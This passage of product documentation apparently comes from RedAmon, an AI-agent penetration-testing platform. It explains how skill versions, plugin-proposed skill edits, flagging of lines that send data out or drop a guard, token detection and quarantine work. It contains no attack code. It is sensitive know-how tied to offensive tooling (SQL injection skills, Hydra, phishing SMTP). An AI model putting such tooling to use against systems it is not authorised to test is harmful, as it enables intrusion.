  permission. When it does not, the skill shows "not applied" with the reason and the factory
  text runs.

**Managing versions.** The **Versions** button on a skill (in Agent Skills settings, or the
"Skill versions" gear-menu item) lists the factory text and every approved version, with
**View** (a read-only before/after against the factory), **Reset to factory**, and **Delete**
for old versions. Version numbers are never reused, so after a deletion or reset the list can
skip a number. **Reset to factory** on a project makes the project follow your account's version
of that skill, or the factory text if you have none.

**Who decides.** Only the owner of the scope — you, for your account; the project's owner, or a
collaborator with Manage when the project is shared, for a project version — or an administrator
acting as them. A RedAmon update that changes a skill's
factory text marks the affected versions "stale"; the factory text runs until you **Review
again**, which shows both the factory change and the version's own change. A version that names
a part RedAmon no longer has is stale too, and can only be deleted.

Plugin skill versions and plugin data are **not** included in a project export or import: they
belong to a plugin installation.

### Plugin proposals for your own skills

A plugin that holds the `override:user_skill.text` permission (Skiller 1.1.0 and later) can
propose a new version of **one of your own skills** that a chat session used. When you start it
from the chat's gear menu, a **skill picker** first lists the skills the agent used in that
session, built-in and yours, with how many turns used each; you pick one.

Saving a proposal for one of your skills **never changes that skill**: **Save as new skill** in
the review window creates a **new** skill of yours, exactly as if you had uploaded a new `.md`.

- **The name** is filled in as the old name with the next ` vN` (`My SQLi flow` → `My SQLi flow
  v2` → `My SQLi flow v3`). You can type another one; it is checked as you type.
- **In a project**, the window offers to **use the new skill there instead of the old one** (on by
  default). Sessions in that project that used the old skill continue with the new one from their
  next message or resume. Without a project (opened from Global Settings) nothing is turned on.
- **Flagged lines** (that send data out, name a host or URL, or drop a guard) must be acknowledged
  before you can save.
- **The saved skill is yours**: in Global Settings with a badge such as "v3 · from My SQLi flow
  v2", in every project's Agent Skills & Tradecraft tab and in the chat drawer; you can toggle, download and
  delete it like any other. It stays if the plugin is disabled or uninstalled.
- **Saving needs the plugin at the version that made the proposal.** A proposal from a plugin that
  is now disabled, uninstalled or updated is not saved: run the plugin again, or delete it.
- **A skill that holds a key or token** in a recognised format (a private key, a JWT, a cloud or
  API token), in its name, description or text, is never given to a plugin; the picker shows why it cannot be picked. Words such as
  "Basic authentication" do not count, and neither does a password written in prose: remove one
  before you pick the skill.
- **Quarantine.** If the plugin catalog revokes the plugin version that proposed a skill you saved,
  RedAmon turns that skill off in every project and marks it **Quarantined** in Global Settings.
  Read it (download it), then **Release** it to use it again, or delete it. Once released it stays
  released, and no new version can be saved from a skill while it is quarantined. The versions you
  saved from it since are quarantined with it, whichever plugin version proposed them, because
  they carry its text on.

Proposals waiting for review show as "N proposals" on the skill's card in Global Settings, and in
the chat's **Skill versions** window under "Your skills", which also lists the family of saved
versions and offers **Delete older versions** (keeps the newest and any version on in a project).

---

## Next Steps

- **[AI Agent Guide](AI-Agent-Guide)** — full guide to the AI agent chat interface, phases, and tools
- **[Project Settings Reference](Project-Settings-Reference)** — configure Hydra, phishing SMTP, and tool phase restrictions
- **[EvoGraph — Attack Chain Evolution](EvoGraph-Attack-Chain-Evolution)** — how attack chains and findings are tracked across sessions
- **[Anatomy of a Think Step](Anatomy-of-a-Think-Step)** — where a skill's workflow and the skill-selection menu are injected into the agent's system prompt, and how `switch_skill` rebinds the active class
